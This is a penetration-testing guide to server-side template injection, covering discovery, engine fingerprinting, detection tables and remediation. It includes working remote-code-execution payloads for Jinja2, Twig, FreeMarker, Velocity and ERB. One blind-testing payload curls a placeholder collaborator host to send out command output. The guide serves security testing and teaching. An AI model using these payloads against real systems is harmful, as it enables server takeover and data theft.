# 🧨 Server-Side Template Injection (SSTI)

SSTI occurs when **user input is rendered directly inside a Template Engine** (e.g. Jinja2, Twig, FreeMarker, Velocity, etc.) instead of being passed only as data into a predefined template.

As a result, an attacker can inject the template engine's **own syntax**, escalating from simple rendering to **arbitrary code execution on the server (RCE)**.

## 🧠 1. What is SSTI?

Many frameworks use a Template Engine to generate HTML/Email/PDF output:

- **Jinja2** (Python – Flask)
- **Twig** (PHP – Symfony)
- **FreeMarker** / **Velocity** (Java – Spring)
- **Smarty** (PHP)
- **ERB** (Ruby)
- **Handlebars / Pug / EJS** (Node.js)
- **Thymeleaf** (Java – Spring)

If user input is concatenated directly into the template string — instead of being passed as a variable into the template's rendering context — the application is vulnerable.

### Vulnerable Code Example (Python / Flask / Jinja2)

```python
from flask import Flask, request, render_template_string

app = Flask(__name__)

@app.route("/greet")
def greet():
    name = request.args.get("name")
    # user input is concatenated directly into the template source
    template = f"Hello {name}!"
    return render_template_string(template)
```

Input: `{{7*7}}`
Rendered output: `Hello 49!` ← confirms template-side execution

### Key Difference from XSS

In XSS, the payload executes in the **victim's browser** (client-side).
In SSTI, the payload executes **inside the template engine on the server** (server-side) and can escalate to full RCE.

## 📍 2. Where to Look (Attack Surface & Discovery)

### Parameters & Features Prone to SSTI

- **Personalized/named forms:** `name`, `username`, `nickname`, `display_name` (greeting/welcome pages)
- **Report & PDF generation:** any "Preview" or "Generate Report" feature
- **Template-based email sending:** invoice, newsletter, password-reset emails
- **User profile/bio:** fields later rendered on another page (profile, "About me")

> 💡 **Tip — Stored (Second-Order) SSTI via Profile Fields:**
> Don't just check the field you injected into — a lot of SSTI only triggers when the saved value is rendered somewhere *else* in the app. Classic flow:
> 1. Go to `Profile → First Name`, set it to `{{2*2}}`, then **Save**.
> 2. The profile page itself might echo it raw (`{{2*2}}`) and look safe.
> 3. Now check **Member List → that user's Profile** (or any other page that displays the same field): if it renders as `4`, the input passed unchanged through storage but gets evaluated the moment a *different* template consumes it — confirming stored/second-order SSTI even though the original save page looked clean.
- **CMS / Theme editors:** admin panels that let users edit page templates (some WordPress plugins, custom CMSs)
- **URL rewriting / custom error pages:** 404 pages that echo part of the URL
- **Search fields:** some apps build search results through a template engine

### Fingerprinting Clues (Before Testing)

- **Response headers:** `X-Powered-By`, framework-specific cookies (e.g. Flask session cookie), or verbose error messages that leak the engine name (e.g. a stack trace containing `jinja2.exceptions`)
- **File extensions / routes:** `.jsp`, `.php`, `.twig` in page resources
- **Client-side code analysis:** inspecting JS and HTML comments for framework hints

### Discovery Techniques

- **Parameter fuzzing:** `ffuf` / `arjun` to find hidden parameters, same as in command injection
- **Behavioral diffing:** inject simple math expressions (`${7*7}` and `{{7*7}}`) across all inputs and compare against a baseline

## 🧪 3. Testing Methodologies

### 3.1 Initial Detection — Polyglot Payload

Before knowing the exact engine, use a combined payload that probes several syntaxes at once:

```
${{<%[%'"}}%\.
```

If the app errors out or some characters are stripped/processed (rather than echoed raw), SSTI is likely. Move on to engine fingerprinting.

A decision tree for walking through this step by step, starting from `${7*7}` / `{{7*7}}` down to the exact engine (Smarty, Mako, Jinja2, Twig, etc.) — originally from James Kettle's SSTI research on PortSwigger:

![SSTI detection decision tree](https://portswigger.net/cms/images/migration/blog/screen-shot-2015-07-20-at-09-21-56.png)

### 3.2 Math-Based Confirmation per Engine

| Engine | Syntax | Test Payload | Expected Output |
|---|---|---|---|
| Jinja2 (Python) | `{{ }}` | `{{7*7}}` | `49` |
| Twig (PHP) | `{{ }}` | `{{7*7}}` | `49` |
| Smarty (PHP) | `{ }` | `{7*7}` | `49` |
| FreeMarker (Java) | `${ }` | `<#assign x=7*7>${x}` | `49` |
| Velocity (Java) | `# / $` | `#set($x=7*7)$x` | `49` |
| ERB (Ruby) | `<%= %>` | `<%= 7*7 %>` | `49` |
| Thymeleaf (Java) | `${ }` | `${7*7}` | `49` |
| Pug (Node.js) | `#{ }` | `#{7*7}` | `49` |
| Handlebars (Node.js) | `{{ }}` | no expression evaluation by default; test via helper injection | - |

Note: since both Jinja2 and Twig use `{{ }}`, a differential payload is used to disambiguate them, e.g.:

```
{{7*'7'}}
```

- In **Jinja2 (Python):** output is `7777777` (Python string multiplication).
- In **Twig (PHP):** usually errors out or behaves differently (PHP handles string multiplication differently).

### 3.3 From Confirmation to Exploitation (RCE)

Once the engine is confirmed, escalate to OS command execution.

**Jinja2 / Flask — reaching Python classes for RCE:**

```
{{ self.__init__.__globals__.__builtins__.__import__('os').popen('id').read() }}
{{ ''.__class__.__mro__[1].__subclasses__() }}
{{ config.items() }}
```

**Twig — invoking PHP functions:**

```
{{ _self.env.registerUndefinedFilterCallback("exec") }}{{ _self.env.getFilter("id") }}
{{ ['id'] | filter('system') }}
```

**FreeMarker — command execution via `Execute`:**

```
<#assign ex = "freemarker.template.utility.Execute"?new()>${ex("id")}
```

**Velocity — using the Java Runtime:**

```
#set($str=$class.inspect("java.lang.String").type)
#set($chr=$class.inspect("java.lang.Character").type)
#set($ex=$class.inspect("java.lang.Runtime").type.getRuntime().exec("id"))
$ex.waitFor()
```

**ERB (Ruby):**

```
<%= `id` %>
<%= system("id") %>
```

### 3.4 Blind SSTI Detection

When template output is not echoed in the response:

- **Time-based:** use sleep-style calls inside the engine's syntax, e.g. in Jinja2:
  ```
  {{ cycler.__init__.__globals__.os.popen('sleep 5').read() }}
  ```
- **Out-of-Band (OOB):** send command output to an external listener, same idea as in command injection:
  ```
  {{ self.__init__.__globals__.__builtins__.__import__('os').popen('curl http://YOUR-COLLABORATOR/?d=$(id|base64)').read() }}
  ```
  Use `https://app.interactsh.com`, `https://webhook.site`, or Burp Collaborator for OOB.

## ✅ 4. Confirmation & Classification Matrix

| Result Type | Description | Verification Criterion |
|---|---|---|
| **Math Evaluation** | Injected math expression is evaluated and printed | e.g. `{{7*7}}` → `49` in the response |
| **Engine Fingerprint** | Differential payload (e.g. `7*'7'`) behaves differently | Output matches the engine-specific behavior from the table in 3.2 |
| **RCE Confirmed (Non-blind)** | OS command output is directly reflected in the response | Reflection of system info (e.g. `uid=0(root)`) |
| **Blind (Time-based)** | Response delay matches the injected sleep duration | Response time vs. baseline (e.g. +5s) |
| **Out-of-Band (OOB)** | Interaction logged on an external listener | HTTP request or DNS query received on interactsh/webhook.site |

_Note: Always capture a baseline response (without payloads) first to accurately compare timing and output length._

## 🛠️ 5. Tools & Payload Resources

- **tplmap:** dedicated automated tool for detecting and exploiting SSTI (similar to sqlmap, but for template injection)
- **[SSTImap](https://github.com/vladko312/SSTImap):** actively maintained fork/successor of tplmap — automated detection and exploitation of SSTI (and Code Injection) across many engines, with an sqlmap-like CLI
- **Burp Suite:** manual testing, Intruder for payload fuzzing, Collaborator for OOB detection
- **ffuf / Arjun:** parameter discovery
- **PayloadsAllTheThings – Server Side Template Injection:** payload repository covering most engines
- **HackTricks SSTI cheat sheet:** full table of engines distinguished by differential payload behavior

## 🛡️ 6. Prevention & Remediation

- ❌ **Never build templates from user input:** user input must never be used as the template source string, only as data.
- ✅ **Strict separation of template and data:** user input should only be passed as a context variable into a pre-written, static template — never as part of the template source itself.
- ✅ **Sandbox the template engine:** use sandboxed or logic-less modes (e.g. Mustache, or Jinja2's `SandboxedEnvironment`) that restrict access to dangerous objects and methods.
- ✅ **Allowlist filters/functions:** if users must control part of the template logic, expose only a safe, predefined set of functions.
- ✅ **Principle of Least Privilege:** run the application process under a low-privileged OS account to limit the impact of an eventual RCE.


